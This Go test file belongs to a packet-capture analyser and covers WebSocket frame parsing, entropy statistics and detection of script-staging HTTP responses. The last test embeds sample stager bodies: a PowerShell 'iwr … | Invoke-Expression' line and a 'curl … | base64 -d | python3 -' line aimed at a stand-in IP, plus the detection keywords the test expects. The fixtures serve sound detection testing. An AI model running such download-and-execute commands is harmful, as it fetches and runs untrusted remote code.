package pcap

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"strings"
	"testing"
	"time"
)

// buildWSFrame constructs an RFC 6455 WebSocket wire frame.
func buildWSFrame(fin bool, opcode byte, rsv byte, masked bool, maskKey [4]byte, payload []byte) []byte {
	var out bytes.Buffer
	b0 := (rsv & 0x07) << 4
	if fin {
		b0 |= 0x80
	}
	b0 |= opcode & 0x0F
	out.WriteByte(b0)

	var maskBit byte
	if masked {
		maskBit = 0x80
	}
	n := len(payload)
	switch {
	case n < 126:
		out.WriteByte(maskBit | byte(n))
	case n <= 0xFFFF:
		out.WriteByte(maskBit | 126)
		var ext [2]byte
		binary.BigEndian.PutUint16(ext[:], uint16(n))
		out.Write(ext[:])
	default:
		out.WriteByte(maskBit | 127)
		var ext [8]byte
		binary.BigEndian.PutUint64(ext[:], uint64(n))
		out.Write(ext[:])
	}
	if masked {
		out.Write(maskKey[:])
		maskedPayload := make([]byte, n)
		for i := 0; i < n; i++ {
			maskedPayload[i] = payload[i] ^ maskKey[i&3]
		}
		out.Write(maskedPayload)
	} else {
		out.Write(payload)
	}
	return out.Bytes()
}

func makeDeterministicHighEntropyBytes(n int) []byte {
	out := make([]byte, n)
	var x uint32 = 0x13579BDF
	for i := 0; i < n; i++ {
		x ^= x << 13
		x ^= x >> 17
		x ^= x << 5
		out[i] = byte(x)
	}
	return out
}

func TestWebSocket_RFC6455FramesUnmaskingAndStats(t *testing.T) {
	k := newConn("10.0.0.10", "198.51.100.20", 52100, 8080)
	tStart := time.Date(2026, 7, 1, 10, 0, 0, 0, time.UTC)
	k.at = tStart

	upgradeReq := "GET /ws/stream HTTP/1.1\r\n" +
		"Host: 198.51.100.20:8080\r\n" +
		"Upgrade: websocket\r\n" +
		"Connection: Upgrade\r\n" +
		"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n" +
		"Sec-WebSocket-Version: 13\r\n" +
		"Origin: http://198.51.100.20:8080\r\n" +
		"User-Agent: TestWSClient/1.0\r\n\r\n"
	upgradeResp := "HTTP/1.1 101 Switching Protocols\r\n" +
		"Upgrade: WebSocket\r\n" +
		"Connection: Upgrade\r\n" +
		"Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n"

	k.data(true, []byte(upgradeReq))
	k.at = tStart.Add(100 * time.Millisecond)
	k.data(false, []byte(upgradeResp))

	// C2S frame 1: masked Ping control frame (must NOT become FirstC2SPreview)
	k.at = tStart.Add(200 * time.Millisecond)
	k.data(true, buildWSFrame(true, wsOpPing, 0, true, [4]byte{0x11, 0x22, 0x33, 0x44}, []byte("ping")))

	// S2C frame 1: unmasked Pong control frame (must NOT become FirstS2CPreview)
	k.at = tStart.Add(250 * time.Millisecond)
	k.data(false, buildWSFrame(true, wsOpPong, 0, false, [4]byte{}, []byte("ping")))

	// C2S frame 2: masked 7-bit length JSON text frame
	c2sJSON := []byte(`{"type":"register","agent":"host-01"}`)
	k.at = tStart.Add(500 * time.Millisecond)
	k.data(true, buildWSFrame(true, wsOpText, 0, true, [4]byte{0xaa, 0xbb, 0xcc, 0xdd}, c2sJSON))

	// S2C frame 2: unmasked Base64 high-entropy text frame (7-bit length)
	s2cB64 := []byte(base64.StdEncoding.EncodeToString(makeDeterministicHighEntropyBytes(48)))
	k.at = tStart.Add(750 * time.Millisecond)
	k.data(false, buildWSFrame(true, wsOpText, 0, false, [4]byte{}, s2cB64))

	// C2S frame 3: masked 16-bit extended length (> 125 bytes) URL-safe Base64 text frame, split across two TCP segments
	c2sB64Long := []byte(base64.RawURLEncoding.EncodeToString(makeDeterministicHighEntropyBytes(180)))
	f3 := buildWSFrame(true, wsOpText, 0, true, [4]byte{0x5a, 0xa5, 0x3c, 0xc3}, c2sB64Long)
	k.at = tStart.Add(1000 * time.Millisecond)
	k.data(true, f3[:5]) // split right inside header/mask
	k.at = tStart.Add(1050 * time.Millisecond)
	k.data(true, f3[5:40]) // split inside masked payload
	k.at = tStart.Add(1100 * time.Millisecond)
	k.data(true, f3[40:])

	// S2C frame 3: unmasked 16-bit extended length binary frame (200 bytes)
	s2cBin := makeDeterministicHighEntropyBytes(200)
	k.at = tStart.Add(1500 * time.Millisecond)
	k.data(false, buildWSFrame(true, wsOpBinary, 0, false, [4]byte{}, s2cBin))

	// C2S frame 4: masked Close control frame
	k.at = tStart.Add(2100 * time.Millisecond)
	k.data(true, buildWSFrame(true, wsOpClose, 0, true, [4]byte{0x01, 0x02, 0x03, 0x04}, []byte{0x03, 0xe8}))

	an := analyze(t, k.frames)

	// HTTP 101 handshake transaction must still be emitted accurately.
	if len(an.HTTP) != 1 {
		t.Fatalf("got %d HTTP transactions, want 1 (HTTP 101 handshake)", len(an.HTTP))
	}
	if an.HTTP[0].Status != 101 || an.HTTP[0].URI != "/ws/stream" || an.HTTP[0].Host != "198.51.100.20:8080" {
		t.Errorf("unexpected HTTP 101 tx: %+v", an.HTTP[0])
	}

	if len(an.WebSockets) != 1 {
		t.Fatalf("got %d WebSocket sessions, want 1", len(an.WebSockets))
	}
	ws := an.WebSockets[0]
	if ws.SrcIP.String() != "10.0.0.10" || ws.SrcPort != 52100 || ws.DstIP.String() != "198.51.100.20" || ws.DstPort != 8080 {
		t.Errorf("endpoints mismatch: %+v", ws)
	}
	if ws.Host != "198.51.100.20:8080" || ws.URI != "/ws/stream" || ws.Origin != "http://198.51.100.20:8080" || ws.UserAgent != "TestWSClient/1.0" {
		t.Errorf("metadata mismatch: host=%q uri=%q origin=%q ua=%q", ws.Host, ws.URI, ws.Origin, ws.UserAgent)
	}
	if ws.SecWebSocketKey != "dGhlIHNhbXBsZSBub25jZQ==" {
		t.Errorf("SecWebSocketKey=%q", ws.SecWebSocketKey)
	}
	if ws.FramesC2S != 4 || ws.FramesS2C != 3 {
		t.Errorf("frames c2s=%d s2c=%d, want 4/3", ws.FramesC2S, ws.FramesS2C)
	}
	wantBytesC2S := uint64(4 + len(c2sJSON) + len(c2sB64Long) + 2)
	wantBytesS2C := uint64(4 + len(s2cB64) + len(s2cBin))
	if ws.BytesC2S != wantBytesC2S || ws.BytesS2C != wantBytesS2C {
		t.Errorf("bytes c2s=%d (want %d) s2c=%d (want %d)", ws.BytesC2S, wantBytesC2S, ws.BytesS2C, wantBytesS2C)
	}
	if ws.TextFrames != 3 || ws.BinaryFrames != 1 || ws.ControlFrames != 3 {
		t.Errorf("frame types text=%d binary=%d control=%d, want 3/1/3", ws.TextFrames, ws.BinaryFrames, ws.ControlFrames)
	}
	if ws.Base64FrameCount != 2 {
		t.Errorf("Base64FrameCount=%d, want 2", ws.Base64FrameCount)
	}
	if ws.JSONFrameCount != 1 {
		t.Errorf("JSONFrameCount=%d, want 1", ws.JSONFrameCount)
	}
	if ws.FirstC2SPreview != string(c2sJSON) {
		t.Errorf("FirstC2SPreview=%q, want %q", ws.FirstC2SPreview, string(c2sJSON))
	}
	if ws.FirstS2CPreview != string(s2cB64) {
		t.Errorf("FirstS2CPreview=%q, want %q", ws.FirstS2CPreview, string(s2cB64))
	}
	if ws.EntropyC2S < 4.5 || ws.EntropyS2C < 5.5 {
		t.Errorf("expected high entropy on base64/binary payloads, got c2s=%.3f s2c=%.3f", ws.EntropyC2S, ws.EntropyS2C)
	}
	if dur := ws.LastTS.Sub(ws.FirstTS); dur != 2*time.Second {
		t.Errorf("duration=%v, want 2s (first=%v last=%v)", dur, ws.FirstTS, ws.LastTS)
	}
}

func TestWebSocket_UnmaskingLowEntropyAndPiggybackedFrame(t *testing.T) {
	k := newConn("10.0.0.11", "203.0.113.50", 52200, 80)
	req := "GET /chat HTTP/1.1\r\nHost: chat.example.com\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"
	// Piggyback an unmasked binary frame right after the HTTP 101 headers in the same segment.
	binPayload := []byte{0xde, 0xad, 0xbe, 0xef, 0x00, 0x01, 0x02, 0x03}
	respWithFrame := append(
		[]byte("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"),
		buildWSFrame(true, wsOpBinary, 0, false, [4]byte{}, binPayload)...,
	)
	k.data(true, []byte(req))
	k.data(false, respWithFrame)

	// Send 128 identical 'A' bytes masked with a 4-byte key: after unmasking, entropy MUST be 0.0.
	plainA := bytes.Repeat([]byte{'A'}, 128)
	k.data(true, buildWSFrame(true, wsOpText, 0, true, [4]byte{0x12, 0x34, 0x56, 0x78}, plainA))

	an := analyze(t, k.frames)
	if len(an.WebSockets) != 1 {
		t.Fatalf("got %d WebSocket sessions, want 1", len(an.WebSockets))
	}
	ws := an.WebSockets[0]
	if ws.FramesC2S != 1 || ws.FramesS2C != 1 {
		t.Fatalf("frames c2s=%d s2c=%d, want 1/1", ws.FramesC2S, ws.FramesS2C)
	}
	if ws.EntropyC2S != 0 {
		t.Errorf("masked uniform payload after unmasking should have entropy 0.0, got %.3f", ws.EntropyC2S)
	}
	if ws.FirstC2SPreview != string(plainA) {
		t.Errorf("FirstC2SPreview mismatch: len=%d", len(ws.FirstC2SPreview))
	}
	if ws.FirstS2CPreview != "hex:deadbeef00010203" {
		t.Errorf("FirstS2CPreview=%q, want hex:deadbeef00010203", ws.FirstS2CPreview)
	}
}

func TestWebSocket_RejectMalformedReservedBitsAndOversizedFrame(t *testing.T) {
	// 1. Frame with RSV1 bit set must abort that direction cleanly after counting prior valid frame.
	k1 := newConn("10.0.0.12", "203.0.113.51", 52300, 8080)
	k1.data(true, []byte("GET /ws HTTP/1.1\r\nHost: ws.example.com\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"))
	k1.data(false, []byte("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"))
	k1.data(true, buildWSFrame(true, wsOpText, 0, true, [4]byte{1, 2, 3, 4}, []byte("valid-frame")))
	// Malformed frame with RSV1=1 (rsv=0x04)
	k1.data(true, buildWSFrame(true, wsOpText, 0x04, true, [4]byte{1, 2, 3, 4}, []byte("bad-rsv")))
	// S2C direction must remain unaffected
	k1.data(false, buildWSFrame(true, wsOpText, 0, false, [4]byte{}, []byte("server-still-ok")))

	// 2. Oversized 64-bit length (> 16 MiB) must abort cleanly without OOM or panic.
	k2 := newConn("10.0.0.13", "203.0.113.52", 52301, 8080)
	k2.at = t0.Add(time.Second)
	k2.data(true, []byte("GET /ws2 HTTP/1.1\r\nHost: ws2.example.com\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"))
	k2.data(false, []byte("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n"))
	var hugeHdr [14]byte
	hugeHdr[0] = 0x82 // FIN + binary
	hugeHdr[1] = 0x80 | 127
	binary.BigEndian.PutUint64(hugeHdr[2:10], uint64(maxWSFramePayload+1))
	k2.data(true, hugeHdr[:])

	// 3. Non-WebSocket 101 (e.g. h2c) must NOT produce a WebSocket session.
	k3 := newConn("10.0.0.14", "203.0.113.53", 52302, 80)
	k3.at = t0.Add(2 * time.Second)
	k3.data(true, []byte("GET / HTTP/1.1\r\nHost: h2c.example.com\r\nUpgrade: h2c\r\nConnection: Upgrade\r\n\r\n"))
	k3.data(false, []byte("HTTP/1.1 101 Switching Protocols\r\nUpgrade: h2c\r\nConnection: Upgrade\r\n\r\n"))

	var fr []frame
	fr = append(fr, k1.frames...)
	fr = append(fr, k2.frames...)
	fr = append(fr, k3.frames...)

	an := analyze(t, fr)
	if len(an.WebSockets) != 2 {
		t.Fatalf("got %d WebSockets, want 2 (k1 and k2, not h2c k3)", len(an.WebSockets))
	}
	if an.WebSockets[0].FramesC2S != 1 || an.WebSockets[0].FramesS2C != 1 {
		t.Errorf("k1 frames=%d/%d, want 1/1", an.WebSockets[0].FramesC2S, an.WebSockets[0].FramesS2C)
	}
	if an.WebSockets[0].FirstC2SPreview != "valid-frame" || an.WebSockets[0].FirstS2CPreview != "server-still-ok" {
		t.Errorf("k1 previews=%q / %q", an.WebSockets[0].FirstC2SPreview, an.WebSockets[0].FirstS2CPreview)
	}
	if an.WebSockets[1].FramesC2S != 0 {
		t.Errorf("k2 oversized frame must be rejected cleanly, got FramesC2S=%d", an.WebSockets[1].FramesC2S)
	}
}

func TestHTTP_PlaintextScriptStagingMetadata(t *testing.T) {
	// 1. Small .bat script with application/x-msdos-program
	batBody := "@echo off\r\npowershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"iwr http://198.51.100.10/p.ps1 | Invoke-Expression\"\r\n"
	k1 := newConn("10.0.0.20", "198.51.100.10", 53100, 8080)
	k1.data(true, []byte("GET /stage.bat HTTP/1.1\r\nHost: 198.51.100.10:8080\r\nUser-Agent: curl/8.5.0\r\n\r\n"))
	k1.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/x-msdos-program\r\nContent-Length: %d\r\n\r\n%s", len(batBody), batBody)))

	// 2. Shell script with text/plain and > 512 bytes (preview capped at 512, indicators detected beyond 512)
	shBody := "#!/bin/sh\n" + strings.Repeat("# comment padding line for length\n", 18) + "curl -fsSL http://198.51.100.10/a | base64 -d | python3 -\n"
	k2 := newConn("10.0.0.20", "198.51.100.10", 53101, 8080)
	k2.at = t0.Add(time.Second)
	k2.data(true, []byte("GET /install.sh HTTP/1.1\r\nHost: 198.51.100.10:8080\r\n\r\n"))
	k2.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Length: %d\r\n\r\n%s", len(shBody), shBody)))

	// 3. Negative: PE binary served as application/x-msdos-program must NOT populate body_preview/script_indicators
	peBody := append([]byte{0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00}, bytes.Repeat([]byte{0x00, 0xff}, 40)...)
	k3 := newConn("10.0.0.20", "198.51.100.10", 53102, 8080)
	k3.at = t0.Add(2 * time.Second)
	k3.data(true, []byte("GET /tool.exe HTTP/1.1\r\nHost: 198.51.100.10:8080\r\n\r\n"))
	k3.data(false, append([]byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: application/x-msdos-program\r\nContent-Length: %d\r\n\r\n", len(peBody))), peBody...))

	// 4. Negative: Normal HTML page mentioning powershell in documentation text must NOT trigger script staging metadata
	htmlBody := "<html><body><p>How to use powershell and curl safely.</p></body></html>"
	k4 := newConn("10.0.0.20", "203.0.113.10", 53103, 80)
	k4.at = t0.Add(3 * time.Second)
	k4.data(true, []byte("GET /docs/guide.html HTTP/1.1\r\nHost: docs.example.com\r\n\r\n"))
	k4.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n%s", len(htmlBody), htmlBody)))

	// 5. Negative: Benign text/plain robots.txt must NOT trigger script staging metadata
	robotsBody := "User-agent: *\nDisallow: /private\n"
	k5 := newConn("10.0.0.20", "203.0.113.10", 53104, 80)
	k5.at = t0.Add(4 * time.Second)
	k5.data(true, []byte("GET /robots.txt HTTP/1.1\r\nHost: docs.example.com\r\n\r\n"))
	k5.data(false, []byte(fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n%s", len(robotsBody), robotsBody)))

	var fr []frame
	for _, k := range []*conn{k1, k2, k3, k4, k5} {
		fr = append(fr, k.frames...)
	}

	an := analyze(t, fr)
	if len(an.HTTP) != 5 {
		t.Fatalf("got %d HTTP tx, want 5", len(an.HTTP))
	}

	tx1 := an.HTTP[0]
	if !strings.Contains(tx1.ResponseBodyPreview, "powershell.exe -NoProfile") {
		t.Errorf("tx1 ResponseBodyPreview=%q", tx1.ResponseBodyPreview)
	}
	for _, want := range []string{"powershell", "iwr", "invoke-expression"} {
		if !containsStr(tx1.ScriptIndicators, want) {
			t.Errorf("tx1 ScriptIndicators=%v, missing %q", tx1.ScriptIndicators, want)
		}
	}

	tx2 := an.HTTP[1]
	if len(tx2.ResponseBodyPreview) == 0 || len(tx2.ResponseBodyPreview) > maxRespBodyPreview {
		t.Errorf("tx2 ResponseBodyPreview len=%d, want 1..%d", len(tx2.ResponseBodyPreview), maxRespBodyPreview)
	}
	for _, want := range []string{"python", "curl", "base64"} {
		if !containsStr(tx2.ScriptIndicators, want) {
			t.Errorf("tx2 ScriptIndicators=%v, missing %q", tx2.ScriptIndicators, want)
		}
	}

	tx3 := an.HTTP[2]
	if tx3.ResponseBodyPreview != "" || len(tx3.ScriptIndicators) != 0 {
		t.Errorf("binary PE must not produce script preview/indicators: preview=%q ind=%v", tx3.ResponseBodyPreview, tx3.ScriptIndicators)
	}

	tx4 := an.HTTP[3]
	if tx4.ResponseBodyPreview != "" || len(tx4.ScriptIndicators) != 0 {
		t.Errorf("benign HTML must not produce script preview/indicators: preview=%q ind=%v", tx4.ResponseBodyPreview, tx4.ScriptIndicators)
	}

	tx5 := an.HTTP[4]
	if tx5.ResponseBodyPreview != "" || len(tx5.ScriptIndicators) != 0 {
		t.Errorf("benign robots.txt must not produce script preview/indicators: preview=%q ind=%v", tx5.ResponseBodyPreview, tx5.ScriptIndicators)
	}
}
